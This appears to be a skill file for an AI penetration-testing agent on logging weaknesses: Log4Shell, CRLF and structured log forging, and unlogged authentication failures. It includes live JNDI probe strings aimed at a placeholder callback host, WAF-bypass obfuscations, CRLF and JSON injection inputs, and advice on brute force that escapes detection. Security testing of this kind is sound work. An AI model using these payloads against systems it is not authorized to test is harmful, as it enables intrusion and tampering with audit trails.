---
name: security-logging-failures
description: "Test Log4Shell (JNDI), CRLF log injection, log forging vs ELK/Splunk, auth logging blind spots. Use when Java apps, user input in logs, failed logins lack audit. Keywords: Log4Shell, log4j, JNDI, CRLF, audit trail, Elasticsearch injection."
tags: [worker]
---

# Security Logging Failures

**Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed..**

Logging vulns include attacks **through** logs (injecting payloads processed by downstream systems) + attacks **against** logs (exploiting coverage gaps to operate undetected). Log4Shell showed logging frameworks themselves are attack vectors. CRLF injection + structured log forging manipulate audit trails. Unlogged auth failures enable sustained brute force without alerts.

## Reconnaissance & Detection

- Identify all user-input fields possibly logged: User-Agent, Referer, X-Forwarded-For, usernames, search queries, file names, JSON/XML values, GraphQL args, WebSocket messages
- Identify log aggregation stack: exposed Kibana (`/app/kibana`), Elasticsearch (`/_cat/indices`), Splunk (`/en-US/app/search/`), Grafana (`/login`) — downstream targets for log injection
- Check auth logging by attempting login with invalid credentials, verify whether failures appear in accessible monitoring
- Search exposed Maven/Gradle dependency files containing `log4j-core` or `logback-classic`

## Exploitation Decision Tree

| Observation / Indicator | Technique | Reference |
|------------------------|-----------|-----------|
| Java application; `log4j-core` in dependencies or classpath | Log4Shell — JNDI injection via logged user input | [log4shell-detection.md](references/log4shell-detection.md) |
| Java application; unknown logging library; user input in error messages | Log4Shell — test all input surfaces with `${jndi:dns://...}` probe | [log4shell-detection.md](references/log4shell-detection.md) |
| WAF blocks `${jndi:` pattern | Log4Shell — WAF bypass via nested evaluation: `${${lower:j}ndi:...}` | [log4shell-detection.md](references/log4shell-detection.md) |
| User input appears in log files or log viewer | CRLF injection — forge fake log entries via `%0d%0a` | [crlf-log-injection.md](references/crlf-log-injection.md) |
| Application logs in structured format (JSON, XML) | Structured log forging — inject extra fields or break JSON structure | [log-forging-techniques.md](references/log-forging-techniques.md) |
| Elasticsearch/Kibana accessible; logs ingested from application | Elasticsearch query injection via log field values; Kibana stored XSS | [log-forging-techniques.md](references/log-forging-techniques.md) |
| Logs rendered in terminal or CLI tool | ANSI escape sequence injection for terminal manipulation | [log-forging-techniques.md](references/log-forging-techniques.md) |
| Failed login attempts do not appear in monitoring | Unlogged auth failures — undetected brute force possible | [unlogged-auth-failures.md](references/unlogged-auth-failures.md) |
| API key validation returns 401 but no log entry generated | API key brute force without detection | [unlogged-auth-failures.md](references/unlogged-auth-failures.md) |
| Rate limiting active but no persistent log of blocked attempts | Rate limit bypass via distributed IPs without audit trail | [unlogged-auth-failures.md](references/unlogged-auth-failures.md) |

## Methodology

1. **Map logging surface** — Identify all user-input fields reaching log statements: HTTP headers, auth fields, search queries, file upload names, JSON/XML values, GraphQL args, WebSocket messages.
2. **Test Log4Shell** — Java targets: inject `${jndi:dns://COLLABORATOR.example.com/}` into every input. Blocked → try `${${lower:j}ndi:...}` and `${${::-j}${::-n}${::-d}${::-i}:...}`. Monitor DNS callbacks.
3. **Test log injection** — CRLF: inject `%0d%0aFAKE_LOG_ENTRY` into logged fields. Structured: inject `", "admin": true` for JSON logs or closing tags for XML. Assess impact on downstream Elasticsearch/Kibana/Splunk.
4. **Assess auth logging coverage** — Attempt invalid logins across all auth endpoints (web, API, OAuth, API key). Verify whether failures generate log entries in accessible monitoring.
5. **Document findings** — Record injection point, payload, evidence (log screenshot, DNS callback, modified audit trail), downstream impact.

> **Adapt to context.** Methodology = preferred starting framework, not rigid checklist. Use target-specific knowledge (architecture, framework, observed behaviour, prior findings) to re-prioritise, skip steps, modify techniques. If documented techniques yield nothing, step back and reason: target's tech stack, unusual behaviours observed, untested attack variations for this vuln class. Generate and test those hypotheses before concluding.

## Technique Reference Index

### Log Framework Exploitation

| Reference | Covers |
|-----------|--------|
| [log4shell-detection.md](references/log4shell-detection.md) | Log4j identification, JNDI injection via all input surfaces, WAF bypass patterns, DNS/LDAP callback detection |

### Log Injection & Forging

| Reference | Covers |
|-----------|--------|
| [crlf-log-injection.md](references/crlf-log-injection.md) | CRLF injection into log files, fake log entry creation, audit trail manipulation, SIEM false alert generation |
| [log-forging-techniques.md](references/log-forging-techniques.md) | Structured JSON/XML log injection, Elasticsearch query injection via log data, Kibana stored XSS, ANSI escape injection, Splunk field extraction manipulation |

### Logging Coverage Gaps

| Reference | Covers |
|-----------|--------|
| [unlogged-auth-failures.md](references/unlogged-auth-failures.md) | Identifying unlogged authentication endpoints, API key validation gaps, OAuth token validation blind spots, undetected brute force and credential stuffing |
